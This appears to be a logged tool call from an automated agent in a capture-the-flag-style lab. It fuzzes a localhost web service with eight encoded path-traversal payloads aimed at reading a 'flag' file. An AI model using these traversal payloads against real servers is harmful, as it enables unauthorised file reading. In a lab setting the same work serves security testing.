# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"fuzztag":true,"include-code":"200,301,302,403","max-requests":8,"method":"GET","url":"http://127.0.0.1:32854{{params(p)}}","variables":{"p":["/static/%2e%2e%2fflag","/static/....//flag","/static/..%252fflag","/static/.%2e/flag","/static/img/..%2fflag","/static/css/../flag","/static/js/../flag","/static/..\\flag"]}}}
```

